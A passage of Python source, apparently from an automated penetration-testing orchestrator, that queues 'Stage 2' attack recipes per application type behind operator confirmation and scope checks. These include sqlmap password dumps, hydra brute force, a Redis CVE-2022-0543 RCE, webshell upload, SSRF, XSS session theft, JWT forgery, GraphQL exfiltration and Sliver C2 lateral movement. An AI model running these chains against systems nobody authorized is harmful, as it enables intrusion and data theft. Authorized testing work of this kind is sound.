                f"--current-user --dbs --passwords --dump"
            )
            add(
                "sqlmap",
                sql_cmd,
                "confirm",
                "Stage 2 sqlmap POST against GraphQL endpoint (CONFIRM)",
                gql,
                vector="sqli",
            )
        if "xss_candidate" in tags and "xss_tested" not in tags and "xss_exploited" not in tags:
            if not tool_binary_available("blazar-attack"):
                add(
                    "blazar-probe",
                    build_blazar_probe("xss", path_url(gql)),
                    "confirm",
                    "Stage 2 GraphQL/UI XSS reflection probe (CONFIRM)",
                    gql,
                    vector="xss",
                )
    elif app_cls == "rest_api":
        # OpenAPI-driven offensive: code-injection → XXE → SQLi/dump (+ sqlmap chase).
        # Also drain evidence-gated XSS /id= SQLi / adjacent-ID IDOR when surface
        # exists (mixed labs often fingerprint as rest_api).
        api = (
            find_path("/eval", "/user", "/search", "openapi", "swagger", "/api")
            or "/user"
        )
        if tool_binary_available("blazar-attack"):
            if "cmdi_rce" not in tags:
                add(
                    "blazar-attack",
                    build_blazar_attack("cmdi", origin),
                    "confirm",
                    "Stage 2 offensive: REST/OpenAPI code-injection RCE (CONFIRM)",
                    "/eval",
                    vector="cmdi",
                )
            if "xxe_exploited" not in tags:
                add(
                    "blazar-attack",
                    build_blazar_attack("xxe", origin),
                    "confirm",
                    "Stage 2 offensive: REST/OpenAPI XXE (CONFIRM)",
                    "/search",
                    vector="xxe",
                )
            if "sqli_dumped" not in tags:
                sqli_path = (
                    find_path("sqli", "item", "/user", "filter")
                    or "/sqli"
                )
                add(
                    "blazar-attack",
                    build_blazar_attack("sqli", path_url(sqli_path)),
                    "confirm",
                    f"Stage 2 REST/generic SQLi on {sqli_path} (CONFIRM)",
                    sqli_path.split("?", 1)[0],
                    vector="sqli",
                )
            if (
                ("xss_confirmed" in tags or "xss_candidate" in tags or "xss_tested" in tags)
                and "xss_exploited" not in tags
                and "xss_attack_done" not in tags
            ):
                xss_path = (
                    find_path("xss", "search", "create", "comment", "blog")
                    or "/xss"
                )
                # Prefer exact URL from xss_confirmed note when probe landed.
                xss_url = path_url(xss_path)
                for item in state.findings:
                    if str(item.get("tag", "")).lower() != "xss_confirmed":
                        continue
                    note = str(item.get("note", ""))
                    m = re.search(r"(https?://\S+)", note)
                    if m:
                        xss_url = m.group(1).rstrip("),.;")
                        break
                add(
                    "blazar-attack",
                    build_blazar_attack("xss", xss_url),
                    "confirm",
                    f"Stage 2 XSS impact on {xss_path} after probe (CONFIRM)",
                    xss_path,
                    vector="xss",
                )
            elif (
                "xss_candidate" in tags
                and "xss_tested" not in tags
                and "xss_exploited" not in tags
                and tool_binary_available("blazar-probe")
            ):
                xp = find_path("xss", "search", "create") or "/xss"
                add(
                    "blazar-probe",
                    build_blazar_probe("xss", path_url(xp)),
                    "confirm",
                    f"Stage 2 XSS reflection probe on {xp} (CONFIRM)",
                    xp,
                    vector="xss",
                )
        add_basic_hydra()
        add_form_hydra()
        # Prefer sqlmap on /user/1* style after module, not invented ?id=1 on POST-only /user.
        if (
            tool_binary_available("sqlmap")
            and "sqlmap_tested" not in tags
            and "sqlmap_done" not in tags
            and "sqli_dumped" not in tags
        ):
            sql_url = path_url("/user/1")
            add(
                "sqlmap",
                build_sqlmap_scan(sql_url, state),
                "confirm",
                "Stage 2 sqlmap on REST /user/{id} (CONFIRM)",
                "/user/1",
                vector="sqli",
            )
        if "ssrf_candidate" in tags and "ssrf_tested" not in tags:
            add_module_nuclei(api, vector="ssrf", label=f"Stage 2 SSRF-candidate probe on {api}")
        if "xxe_candidate" in tags and "xxe_exploited" not in tags:
            add_module_nuclei(
                "/search",
                vector="xxe",
                label="Stage 2 XXE-candidate surface on /search",
            )
    elif app_cls == "asp_classic":
        if tool_binary_available("blazar-attack"):
            login_path = find_path("login.asp", "Login.asp") or "/Login.asp"
            if "admin_access_proven" not in tags and "auth_proven" not in tags:
                add(
                    "blazar-attack",
                    build_blazar_attack("login", origin),
                    "confirm",
                    "Stage 2 Classic ASP login/SQLi bypass (CONFIRM)",
                    login_path,
                    vector="admin_access",
                )
            if "sqli_dumped" not in tags and "sqli_confirmed" not in tags:
                sqli_path = find_path("showforum.asp", "showthread.asp") or "/showforum.asp?id=0"
                add(
                    "blazar-attack",
                    build_blazar_attack("sqli", origin),
                    "confirm",
                    f"Stage 2 Classic ASP forum SQLi on {sqli_path} (CONFIRM)",
                    sqli_path,
                    vector="sqli",
                )
            if "lfi_proven" not in tags and "data_exfil" not in tags:
                lfi_path = find_path("Templatize.asp", "templatize.asp") or "/Templatize.asp"
                add(
                    "blazar-attack",
                    build_blazar_attack("lfi", origin),
                    "confirm",
                    f"Stage 2 Classic ASP LFI via Templatize.asp (CONFIRM)",
                    lfi_path,
                    vector="lfi",
                )
    elif app_cls == "asp_net":
        if tool_binary_available("blazar-attack"):
            login_path = find_path("login.aspx", "Login.aspx") or "/login.aspx"
            if "admin_access_proven" not in tags and "auth_proven" not in tags:
                add(
                    "blazar-attack",
                    build_blazar_attack("login", origin),
                    "confirm",
                    "Stage 2 ASP.NET acublog login/SQLi bypass (CONFIRM)",
                    login_path,
                    vector="admin_access",
                )
            if "sqli_dumped" not in tags and "sqli_confirmed" not in tags:
                sqli_path = find_path("Comments.aspx", "comments.aspx") or "/Comments.aspx?id=2"
                add(
                    "blazar-attack",
                    build_blazar_attack("sqli", origin),
                    "confirm",
                    f"Stage 2 ASP.NET Comments.aspx SQLi on {sqli_path} (CONFIRM)",
                    sqli_path,
                    vector="sqli",
                )
            if "xss_exploited" not in tags and "xss_confirmed" not in tags:
                xss_path = find_path("Comments.aspx", "ReadNews.aspx") or "/Comments.aspx?id=2"
                add(
                    "blazar-attack",
                    build_blazar_attack("xss", origin),
                    "confirm",
                    f"Stage 2 ASP.NET stored/NewsAd XSS on {xss_path} (CONFIRM)",
                    xss_path,
                    vector="xss",
                )
    elif add_docker_lab_attack_recipes(
        app_cls=app_cls,
        tags=tags,
        origin=origin,
        add=add,
        build_blazar_attack_fn=build_blazar_attack,
        tool_binary_available_fn=tool_binary_available,
        find_path_fn=find_path,
        add_form_hydra_fn=add_form_hydra,
        add_basic_hydra_fn=add_basic_hydra,
        add_sqlmap_fn=add_sqlmap,
    ):
        pass  # N8.2 docker-lab trees (bwapp/juice/…); ranked later
    elif app_cls == "xss_game":
        # Exercise every level frame (L1–L6), not only reflected L1/L4.
        level_paths = list(_APP_CLASS_SEED_PATHS.get("xss_game", ()))
        for entry in extract_session_paths(state, approved_host=host):
            bare = entry.get("path") or ""
            if re.search(r"/level\d+", bare.lower()) and bare not in level_paths:
                level_paths.append(bare)
        if "xss_tested" not in tags and "xss_exploited" not in tags:
            for xp in level_paths:
                add(
                    "blazar-probe",
                    build_blazar_probe("xss", path_url(xp)),
                    "confirm",
                    f"Stage 2 XSS Game probe on {xp} (CONFIRM)",
                    xp,
                    vector="xss",
                )
        if "xss_exploited" not in tags and "xss_attack_done" not in tags:
            for xp in level_paths:
                add(
                    "blazar-attack",
                    build_blazar_attack("xss", path_url(xp)),
                    "confirm",
                    (
                        f"Stage 2 XSS Game impact on {xp} (CONFIRM) — covers reflected, "
                        "DOM post→innerHTML, hash fragment, javascript: next=, gadget"
                    ),
                    xp,
                    vector="xss",
                )
    elif app_cls == "weblogic":
        if tool_binary_available("nuclei") and should_propose_path_nuclei(state):
            add(
                "nuclei",
                build_nuclei_scan(origin, tags="weblogic"),
                "stage2_auto",
                "Stage 2 WebLogic-tagged nuclei on operator origin (Stage 2 auto)",
                "/console",
                vector="path_nuclei",
            )
            # Broader protocol coverage (T3/IIOP/JS) without naming CVEs in prompts.
            host_only = (auth_host or host).split("/")[0]
            port = auth_port or "7001"
            add(
                "nuclei",
                f"nuclei -u {host_only}:{port} -tags weblogic -severity critical,high,medium -silent",
                "confirm",
                "Stage 2 WebLogic network/JS-capable nuclei on host:port (CONFIRM)",
                "/console",
                vector="path_nuclei",
            )
        add_searchsploit_preferred()
        add_form_hydra()
        add_basic_hydra()
        console = find_path("console", "LoginForm") or "/console"
        add_module_nuclei(console, vector="path_nuclei", tags_opt="weblogic")
    elif redis_focus or (app_cls == "redis" and not web_only):
        # Never seed Redis Stage 2 on web-only URL runs (DVWA/etc. + incidental 6379).
        if (
            ("6379" in observed_open_port_numbers(state) or "redis_service" in tags)
            and "redis_info_done" not in tags
        ):
            if tool_binary_available("nmap"):
                add(
                    "nmap",
                    build_redis_info_check(host),
                    "confirm",
                    "Stage 2 Redis redis-info NSE (CONFIRM; port 6379)",
                    "",
                    vector="redis_info",
                )
            elif tool_binary_available("redis-cli"):
                add(
                    "redis-cli",
                    build_redis_cli_ping(host),
                    "confirm",
                    "Stage 2 Redis PING (CONFIRM)",
                    "",
                    vector="redis_info",
                )
        add_searchsploit_preferred()
        if (
            tool_binary_available("redis-cli")
            and "redis_dump" not in tags
            and ("redis_unauth" in tags or "redis_info_done" in tags)
        ):
            add(
                "redis-cli",
                build_redis_cli_keys(host),
                "confirm",
                "Stage 2 Redis KEYS dump (CONFIRM; R2)",
                "",
                vector="redis_dump",
            )
        if (
            tool_binary_available("redis-cli")
            and "redis_rce" not in tags
            and (
                "redis_cve_2022_0543_candidate" in tags
                or redis_cve_2022_0543_evidenced(state)
            )
            and ("redis_unauth" in tags or "redis_info_done" in tags)
        ):
            add(
                "redis-cli",
                build_redis_cve_2022_0543(host),
                "confirm",
                "Stage 2 Redis CVE-2022-0543 Lua RCE (CONFIRM; Debian loadlib)",
                "",
                vector="redis_rce",
            )
        if tool_binary_available("nuclei"):
            # Prefer host:6379 so network/Lua RCE templates can fire (not http://host).
            add(
                "nuclei",
                f"nuclei -u {host}:6379 -tags redis -severity critical,high,medium -silent",
                "confirm",
                "Stage 2 Redis network/Lua nuclei on host:6379 (CONFIRM)",
                "/",
                vector="path_nuclei",
            )
            add(
                "nuclei",
                build_nuclei_scan(host, tags="redis"),
                "confirm",
                "Stage 2 Redis-tagged HTTP nuclei (CONFIRM)",
                "/",
                vector="path_nuclei",
            )
    else:
        # Generic web tree — probe then escalate to attack modules for impact.
        add_form_hydra()
        add_basic_hydra()
        add_sqlmap()
        if "xss_candidate" in tags and "xss_tested" not in tags and "xss_exploited" not in tags:
            # Prefer form/content surfaces (GuardianLeaks-style) over login-only;
            # XSS Game /levelN/frame when seeded; N74 /xss before pad.
            xp = (
                find_path("xss", "level", "frame", "create", "blog", "contact", "comment", "search", "post")
                or find_path("login", "search")
                or "/"
            )
            add(
                "blazar-probe",
                build_blazar_probe("xss", path_url(xp)),
                "confirm",
                f"Stage 2 XSS reflection probe on {xp} (CONFIRM)",
                xp,
                vector="xss",
            )
            # Skip nuclei -tags xss padding when host nuclei already ran.
            if should_propose_path_nuclei(state):
                add_module_nuclei(xp, vector="xss", tags_opt="xss")
        if (
            ("xss_tested" in tags or "xss_confirmed" in tags or "xss_candidate" in tags)
            and "xss_exploited" not in tags
            and "xss_attack_done" not in tags
        ):
            xp = (
                find_path("xss", "level", "frame", "create", "blog", "contact", "comment", "search", "post")
                or find_path("login", "search")
                or "/"
            )
            xss_url = path_url(xp)
            for item in state.findings:
                if str(item.get("tag", "")).lower() != "xss_confirmed":
                    continue
                note = str(item.get("note", ""))
                m = re.search(r"(https?://\S+)", note)
                if m:
                    xss_url = m.group(1).rstrip("),.;")
                    break
            add(
                "blazar-attack",
                build_blazar_attack("xss", xss_url),
                "confirm",
                f"Stage 2 XSS impact (session-steal PoC) on {xp} (CONFIRM)",
                xp,
                vector="xss",
            )
        # PortSwigger Academy / ecommerce: filter?category= WHERE-clause SQLi.
        filter_evidenced = (
            any(
                "filter" in str(item.get("note", "")).lower()
                and "category" in str(item.get("note", "")).lower()
                for item in state.findings
            )
            or any(
                "category=" in (e.get("path") or "").lower()
                or "/filter" in (e.get("path") or "").lower()
                for e in extract_session_paths(state, approved_host=host)
            )
            or "sqli_candidate" in tags
            or "sqlmap_hypothesis" in tags
            or "web-security-academy" in (origin or "").lower()
        )
        if (
            filter_evidenced
            and "sqli_confirmed" not in tags
            and "sqli_dumped" not in tags
            and "sqli_attack_done" not in tags
            and tool_binary_available("blazar-attack")
        ):
            # Prefer harvested /sqli|/item id= sinks over invented Academy filter.
            found_id = find_path("sqli", "item") or ""
            found = find_path("filter", "category") or ""
            if found_id:
                fp = found_id
            elif found and "category=" not in found.lower():
                fp = found.rstrip("/") + "?category=Gifts"
            elif found:
                fp = found
            else:
                fp = "/sqli"
            add(
                "blazar-attack",
                build_blazar_attack("sqli", path_url(fp)),
                "confirm",
                f"Stage 2 generic/Academy SQLi on {fp} (CONFIRM)",
                fp.split("?", 1)[0],
                vector="sqli",
            )
        if "ssrf_candidate" in tags and "ssrf_tested" not in tags and "ssrf_exploited" not in tags:
            sp = (
                find_path("create", "reference", "webhook", "proxy", "fetch", "contact", "url=")
                or find_path("api")
                or "/"
            )
            if tool_binary_available("blazar-probe"):
                add(
                    "blazar-probe",
                    build_blazar_probe("ssrf", path_url(sp)),
                    "confirm",
                    f"Stage 2 SSRF form-field probe on {sp} (CONFIRM)",
                    sp,
                    vector="ssrf",
                )
            if should_propose_path_nuclei(state):
                add_module_nuclei(sp, vector="ssrf")
        if (
            ("ssrf_tested" in tags or "ssrf_candidate" in tags)
            and "ssrf_exploited" not in tags
            and "ssrf_attack_done" not in tags
        ):
            sp = (
                find_path("create", "reference", "webhook", "proxy", "fetch", "contact", "url=")
                or find_path("api")
                or "/"
            )
            add(
                "blazar-attack",
                build_blazar_attack("ssrf", path_url(sp)),
                "confirm",
                f"Stage 2 SSRF impact exploit on {sp} (CONFIRM)",
                sp,
                vector="ssrf",
            )
        if (
            tags & {"code_injection_candidate", "debug_console", "werkzeug_debugger"}
            and "cmdi_rce" not in tags
            and "cmdi_attack_done" not in tags
            and "rce_proof" not in tags
            and app_cls != "wordpress"
            and not wordpress_evidenced(state)
        ):
            cp = (
                find_path("console", "debug", "eval", "exec", "cmd", "shell")
                or find_path("create", "api")
                or "/"
            )
            add(
                "blazar-attack",
                build_blazar_attack("cmdi", path_url(cp)),
                "confirm",
                f"Stage 2 generic code-injection / cmdi on {cp} (CONFIRM)",
                cp,
                vector="cmdi",
            )
        if (
            (
                "upload_candidate" in tags
                or any(
                    "upload" in (e.get("path") or "").lower()
                    for e in extract_session_paths(state, approved_host=host)
                )
            )
            and "webshell_rce" not in tags
            and "upload_attack_done" not in tags
            and app_cls != "wordpress"
            and not wordpress_evidenced(state)
        ):
            up = find_path("upload", "file", "media", "attachment") or "/upload"
            add(
                "blazar-attack",
                build_blazar_attack("upload", path_url(up)),
                "confirm",
                f"Stage 2 generic upload/webshell attempt on {up} (CONFIRM)",
                up,
                vector="upload",
            )

        if (
            (
                "lfi_candidate" in tags
                or any(
                    tok in (e.get("path") or "").lower()
                    for e in extract_session_paths(state, approved_host=host)
                    for tok in ("include", "page=", "file=", "templatize", "path=")
                )
            )
            and "lfi_proven" not in tags
            and "lfi_attack_done" not in tags
            and tool_binary_available("blazar-attack")
            and app_cls != "wordpress"
            and not wordpress_evidenced(state)
        ):
            lp = find_path("include", "page=", "file=", "path=", "templatize") or "/"
            add(
                "blazar-attack",
                build_blazar_attack("lfi", path_url(lp) if "?" in lp else (path_url(lp).rstrip("/") + "/")),
                "confirm",
                f"Stage 2 generic LFI/read on {lp} (CONFIRM)",
                lp.split("?", 1)[0] or "/",
                vector="lfi",
            )

    # F4 deepen when not already covered (cap path-nuclei via shared gate).
    if (
        tool_binary_available("nuclei")
        and app_cls not in {"redis"}
        and should_propose_path_nuclei(state)
    ):
        for path in prioritize_content_paths(state, limit=6, approved_targets=approved_targets):
            low = path.lower()
            if not any(
                token in low
                for token in ("phpinfo", "graphql", "login", "/config", "vulnerabilit", "console")
            ):
                continue
            if any(str(r.get("path")) == path for r in recipes):
                continue
            tags_opt = ""
            if "graphql" in low or app_cls == "graphql":
                tags_opt = "graphql"
            elif app_cls == "weblogic" and "console" in low:
                tags_opt = "weblogic"
            add(
                "nuclei",
                build_nuclei_scan(path_url(path), tags=tags_opt),
                "stage2_auto",
                f"Stage 2 F4 path nuclei on {path} (Stage 2 auto)",
                path,
                vector="path_nuclei",
            )
            break

    # Generics after tree: at most one more path nuclei when gate still open.
    if (
        tool_binary_available("nuclei")
        and app_cls not in {"redis"}
        and should_propose_path_nuclei(state)
    ):
        for path in prioritize_content_paths(
            state, limit=max(1, limit // 2), approved_targets=approved_targets
        ):
            if any(str(r.get("path")) == path for r in recipes):
                continue
            cmd = build_nuclei_scan(path_url(path))
            if " ".join(cmd.split()) in already_cmds:
                continue
            add(
                "nuclei",
                cmd,
                "stage2_auto",
                f"Stage 2 path nuclei on {path} (Stage 2 auto)",
                path,
                vector="path_nuclei",
            )
            break

    if app_cls not in {"weblogic", "redis"} and not redis_focus:
        add_searchsploit_preferred()

    # OWASP ZAP — CONFIRM automated web assessment (Community Burp cannot API-drive).
    if (
        origin
        and app_cls not in {"redis"}
        and not redis_focus
        and resolve_zap_binary()
        and "zap_done" not in tags
        and "zap_alerts" not in tags
    ):
        add(
            "zaproxy",
            build_zap_baseline(origin),
            "confirm",
            "Stage 2 OWASP ZAP reconnaissance (-zapit) (CONFIRM)",
            "/",
            vector="zap_baseline",
        )

    # WPScan only with WordPress evidence.
    if (
        origin
        and wordpress_evidenced(state)
        and tool_binary_available("wpscan")
        and "wpscan_done" not in tags
    ):
        add(
            "wpscan",
            build_wpscan(origin),
            "confirm",
            "Stage 2 WPScan (CONFIRM; WordPress evidenced)",
            "/",
            vector="wpscan",
        )

    if (
        not web_only
        and tool_binary_available("hydra")
        and "22" in observed_open_port_numbers(state)
        and "access_proof" not in tags
        and "hydra_ssh_done" not in tags
    ):
        add(
            "hydra",
            build_hydra_ssh(host),
            "confirm",
            "Stage 2 SSH hydra (CONFIRM; port 22 observed)",
            "",
            vector="ssh_auth",
        )

    if (
        (not web_only or "21" in scope_focus_ports(approved_targets))
        and tool_binary_available("nmap")
        and ("21" in observed_open_port_numbers(state) or "ftp_service" in tags)
        and "ftp_anon_done" not in tags
    ):
        add(
            "nmap",
            build_ftp_anon_check(host),
            "confirm",
            "Stage 2 FTP anonymous check (CONFIRM; port 21)",
            "",
            vector="ftp_anon",
        )

    # R4: after foothold, SCOPE-gated LAN discovery + neighbor recipes.
    # Budget ≥10 so N29 chisel/ligolo/netexec/bloodhound survive truncation
    # alongside classic arp-scan/nmap (Ollama drain visibility).
    if foothold_proven(state) and has_lan_scope(approved_targets):
        for item in lateral_recipes(
            state,
            approved_targets=approved_targets,
            limit=max(10, min(14, max(2, limit // 2) + 4)),
        ):
            add(
                str(item.get("tool", "")),
                str(item.get("command", "")),
                "confirm",
                str(item.get("note", "R4 lateral")),
                str(item.get("path", "")),
                vector=str(item.get("vector", "lateral")),
            )


    if (
        app_cls not in {"redis"}
        and (redis_focus or not web_only)
        and ("6379" in observed_open_port_numbers(state) or "redis_service" in tags)
        and "redis_info_done" not in tags
    ):
        if tool_binary_available("nmap"):
            add(
                "nmap",
                build_redis_info_check(host),
                "confirm",
                "Stage 2 Redis redis-info NSE (CONFIRM; port 6379)",
                "",
                vector="redis_info",
            )
        elif tool_binary_available("redis-cli"):
            add(
                "redis-cli",
                build_redis_cli_ping(host),
                "confirm",
                "Stage 2 Redis PING (CONFIRM)",
                "",
                vector="redis_info",
            )

    if (
        not web_only
        and tool_binary_available("hydra")
        and ("3306" in observed_open_port_numbers(state) or "mysql_service" in tags)
        and "access_proof" not in tags
        and "mysql_creds" not in tags
    ):
        add(
            "hydra",
            build_hydra_mysql(host),
            "confirm",
            "Stage 2 MySQL hydra (CONFIRM; port 3306)",
            "",
            vector="mysql_auth",
        )

    if (
        not web_only
        and ("3306" in observed_open_port_numbers(state) or "mysql_service" in tags)
        and "mysql_dump" not in tags
        and tool_binary_available("mysqldump")
    ):
        dump_user, dump_pass = "root", ""
        cred_note = _finding_note(state, "mysql_creds") or ""
        cred_m = re.search(
            r"login=(\S+)\s+password=(\S+)",
            cred_note,
        )
        if cred_m:
            dump_user, dump_pass = cred_m.group(1), cred_m.group(2)
        add(
            "mysqldump",
            build_mysql_dump(host, user=dump_user, password=dump_pass),
            "confirm",
            "Stage 2 MySQL mysqldump (CONFIRM; R2)",
            "",
            vector="mysql_dump",
        )

    if (
        tool_binary_available("redis-cli")
        and app_cls not in {"redis"}
        and (redis_focus or not web_only)
        and ("6379" in observed_open_port_numbers(state) or "redis_service" in tags)
        and "redis_dump" not in tags
        and ("redis_unauth" in tags or "redis_info_done" in tags)
    ):
        add(
            "redis-cli",
            build_redis_cli_keys(host),
            "confirm",
            "Stage 2 Redis KEYS dump (CONFIRM; R2)",
            "",
            vector="redis_dump",
        )
    if (
        tool_binary_available("redis-cli")
        and app_cls not in {"redis"}
        and (redis_focus or not web_only)
        and ("6379" in observed_open_port_numbers(state) or "redis_service" in tags)
        and "redis_rce" not in tags
        and (
            "redis_cve_2022_0543_candidate" in tags
            or redis_cve_2022_0543_evidenced(state)
        )
        and ("redis_unauth" in tags or "redis_info_done" in tags)
    ):
        add(
            "redis-cli",
            build_redis_cve_2022_0543(host),
            "confirm",
            "Stage 2 Redis CVE-2022-0543 Lua RCE (CONFIRM; Debian loadlib)",
            "",
            vector="redis_rce",
        )

    # After list hit, propose searchsploit -x on first captured path.
    if tool_binary_available("searchsploit") and "searchsploit_path" in tags:
        sp_path = _finding_note(state, "searchsploit_path") or ""
        xcmd = build_searchsploit_exploit(sp_path)
        if xcmd and "searchsploit_x_done" not in tags:
            add(
                "searchsploit",
                xcmd,
                "confirm",
                f"Stage 2 searchsploit -x {sp_path} (CONFIRM; R2)",
                sp_path,
                vector="version_exploit",
            )

    # Offline hashcat when hash_candidate evidenced (hydra stays for live auth).
    for item in hashcat_offline_recipes(
        state, approved_targets=approved_targets, limit=2
    ):
        add(
            str(item.get("tool") or "hashcat"),
            str(item.get("command") or ""),
            "confirm",
            str(item.get("note") or "Offline hashcat (CONFIRM)"),
            str(item.get("path") or ""),
            vector=str(item.get("vector") or "hashcat_offline"),
        )

    # N29 Parrot extra-tools (subfinder/httpx Stage-1; ffuf/dalfox/arjun/john CONFIRM).
    try:
        from blazar_core.parrot_tools import parrot_recon_recipes

        for item in parrot_recon_recipes(
            state,
            approved_targets=approved_targets or (),
            host=host or "",
            origin=origin or "",
            web_only=web_only,
            tags=tags,
            already={" ".join(c.split()) for c in state.executed_commands},
            tool_available=tool_binary_available,
            # N49: room for N29 + hist/GHDB/Censys/ASN ahead of pad fuzz.
            limit=14,
        ):
            add(
                str(item.get("tool") or ""),
                str(item.get("command") or ""),
                str(item.get("gate") or "confirm"),
                str(item.get("note") or "N29 parrot tool"),
                str(item.get("path") or ""),
                vector=str(item.get("vector") or "content_discovery"),
            )
    except Exception:  # noqa: BLE001 — fail-open
        pass

    # N64: Node/Express/Next cheatsheet → CONFIRM proto/SSRF/deser (stamp-gated).
    if "nodejs_stack_candidate" in tags:
        try:
            from blazar_core.nodejs_recipes import nodejs_confirm_recipes

            for recipe in nodejs_confirm_recipes(
                state,
                approved_targets=approved_targets,
                tool_binary_available_fn=tool_binary_available,
                already_cmds=already_cmds,
                # Cap 2 so N42 hist/GHDB keep budget under deep Next.js.
                limit=2,
                build_blazar_attack_fn=build_blazar_attack,
            ):
                add(
                    str(recipe.get("tool", "blazar-attack")),
                    str(recipe.get("command", "")),
                    str(recipe.get("gate", "confirm")),
                    str(recipe.get("note", "")),
                    str(recipe.get("path", "/")),
                    vector=str(recipe.get("vector", "nodejs_stack")),
                )
        except Exception:  # noqa: BLE001
            pass

    # Sliver C2 (replaces Metasploit) — daemon → listener → implant → sessions.
    for item in sliver_recipes(state, approved_targets=approved_targets or (), limit=4):
        add(
            str(item.get("tool") or "sliver-client"),
            str(item.get("command") or ""),
            "confirm",
            str(item.get("note") or "Sliver (CONFIRM)"),
            str(item.get("path") or ""),
            vector=str(item.get("vector") or "sliver"),
        )

    # Track B Task 10 + N11.3 — JWT active exploit (CONFIRM; decode/crack≠ATO).
    if (
        "jwt_candidate" in tags
        and "jwt_tested" not in tags
        and "jwt_proven" not in tags
        and "jwt_ato_proven" not in tags
        and origin
    ):
        add(
            "blazar-attack",
            build_blazar_attack("jwt", origin.rstrip("/") + "/"),
            "confirm",
            "Stage 2 JWT active (CONFIRM; alg:none/HMAC/kid/jku — decode≠ATO)",
            "/",
            vector="jwt",
        )
    # N11 GraphQL dig / exfil / batch — evidence-gated CONFIRM.
    if (
        (
            "graphql_endpoint" in tags
            or "graphql_schema_signal" in tags
            or app_cls == "graphql"
        )
        and "graphql_exfil_done" not in tags
        and origin
        and tool_binary_available("blazar-attack")
    ):
        add(
            "blazar-attack",
            build_blazar_attack("graphql_exfil", origin.rstrip("/") + "/"),
            "confirm",
            "Stage 2 GraphQL sensitive query exfil (CONFIRM; schema≠Access)",
            "/graphql",
            vector="graphql_exfil",
        )
        add(
            "blazar-attack",
            build_blazar_attack("graphql_batch", origin.rstrip("/") + "/"),
            "confirm",
            "Stage 2 GraphQL alias-batch login brute (CONFIRM; ≤100k)",
            "/graphql",
            vector="graphql_batch",
        )
        if "ssrf_candidate" in tags or "graphql_schema_signal" in tags or app_cls == "graphql":
            add(
                "blazar-attack",
                build_blazar_attack("ssrf", origin.rstrip("/") + "/"),
                "confirm",
                "Stage 2 GraphQL resolver SSRF + OAST (CONFIRM)",
                "/graphql",
                vector="graphql_ssrf",
            )
        if "idor_candidate" in tags or "graphql_schema_signal" in tags or app_cls == "graphql":
            add(
                "blazar-attack",
                build_blazar_attack("idor", origin.rstrip("/") + "/"),
                "confirm",
                "Stage 2 GraphQL IDOR (+ dual-session B when set)",
                "/graphql",
                vector="graphql_idor",
            )
    if (
        "idor_candidate" in tags
        and "idor_tested" not in tags
        and "idor_proven" not in tags
        and origin
    ):
        idor_path = "/"
        idor_url = origin.rstrip("/") + "/"
        for entry in extract_session_paths(state, approved_host=host):
            bare = entry.get("path") or ""
            if re.search(r"(?i)(?:userId|accountId|orderId)=\d+", bare) or re.search(
                r"(?i)/(?:api/(?:users?|orders?|order|objects?)|objects?|users?)/\d+",
                bare,
            ):
                idor_path = bare.split("?")[0] or "/"
                if bare.startswith("http"):
                    idor_url = bare
                else:
                    # Prefer full note URL from content_paths when present.
                    note_blob = " ".join(
                        str(i.get("note", ""))
                        for i in state.findings
                        if str(i.get("tag", "")).lower() == "content_paths"
                    )
                    m = re.search(
                        r"(https?://[^\s,]+(?:userId|accountId|orderId)=\d+)",
                        note_blob,
                        re.I,
                    )
                    if m:
                        idor_url = m.group(1)
                    else:
                        idor_url = (
                            origin.rstrip("/")
                            + (bare if bare.startswith("/") else f"/{bare}")
                        )
                # Never leak space-joined content_paths into argv URLs.
                if re.search(r"\s", idor_url) or re.search(r"\s", idor_path):
                    idor_path = "/"
                    idor_url = origin.rstrip("/") + "/"
                break
        # Also mine content_paths notes for query-string / path-id surfaces.
        if idor_path == "/":
            for item in state.findings:
                if str(item.get("tag", "")).lower() != "content_paths":
                    continue
                note = str(item.get("note", ""))
                m = re.search(
                    r"(/[^\s,]*\?(?:[^&\s,]*&)*(?:userId|accountId|orderId)=\d+)",
                    note,
                    re.I,
                )
                if m:
                    bare = m.group(1)
                    idor_path = bare.split("?")[0] or "/account"
                    idor_url = origin.rstrip("/") + bare
                    break
                m2 = re.search(
                    r"(/(?:api/(?:users?|orders?|order|objects?)|objects?|users?)/\d+)",
                    note,
                    re.I,
                )
                if m2:
                    idor_path = m2.group(1)
                    idor_url = origin.rstrip("/") + idor_path
                    break
        # Seed adjacent-ID when surface mentions order/object APIs (N74/N16).
        if idor_path == "/":
            note_blob = " ".join(
                str(i.get("note", "")) for i in state.findings
            ).lower()
            path_blob = " ".join(
                (e.get("path") or "")
                for e in extract_session_paths(state, approved_host=host)
            ).lower()
            blob = f"{note_blob} {path_blob}"
            if "/api/order" in blob or "order_secret" in blob:
                idor_path = "/api/order/1"
                idor_url = origin.rstrip("/") + "/api/order/1"
            elif "/object/" in blob or re.search(r"(?i)\b/object\b", blob):
                idor_path = "/object/1"
                idor_url = origin.rstrip("/") + "/object/1"
            elif "idor_candidate" in tags:
                # Default adjacent-ID seed when IDOR was harvested without a path.
                idor_path = "/api/order/1"
                idor_url = origin.rstrip("/") + "/api/order/1"
        dual_note = ""
        dual_ready = bool(
            resolve_operator_http_cookie(state)
            and (
                str(getattr(state, "http_cookie_b", "") or "").strip()
                or str(os.environ.get("BLAZAR_HTTP_COOKIE_B", "") or "").strip()
                or str(os.environ.get("BLAZAR_AUTH_B", "") or "").strip()
            )
        )
        if dual_ready:
            dual_note = " dual-session A/B ready"
        add(
            "blazar-attack",
            build_blazar_attack("idor", idor_url),
            "confirm",
            (
                f"Stage 2 IDOR adjacent-id probe on {idor_path} (CONFIRM; "
                "SUCCESS needs foreign-object body — never HTTP 200 alone)"
                f"{dual_note}"
            ),
            idor_path,
            vector="idor",
        )
        # N16 AuthZ / BOLA matrix — rank after Access-bearing when ≥2 sessions.
        if dual_ready and "bola_proven" not in tags and "authz_bypass_proven" not in tags:
            add(
                "blazar-attack",
                build_blazar_attack("authz_matrix", idor_url),
                "confirm",
                (
                    "Stage 2 AuthZ/BOLA matrix (roles×tenants×objects; CONFIRM; "
                    "bola_signal≠Access; bola_proven needs foreign private data)"
                ),
                idor_path,
                vector="authz_matrix",
            )

    # N16: dual-session ready without idor_candidate still drains AuthZ matrix.
    # N44: also when bfla_candidate evidenced (Autorize vertical deepen).
    if (
        origin
        and tool_binary_available("blazar-attack")
        and resolve_operator_http_cookie(state)
        and (
            str(getattr(state, "http_cookie_b", "") or "").strip()
            or str(os.environ.get("BLAZAR_HTTP_COOKIE_B", "") or "").strip()
            or str(os.environ.get("BLAZAR_AUTH_B", "") or "").strip()
        )
        and "bola_proven" not in tags
        and "authz_bypass_proven" not in tags
        and "bfla_proven" not in tags
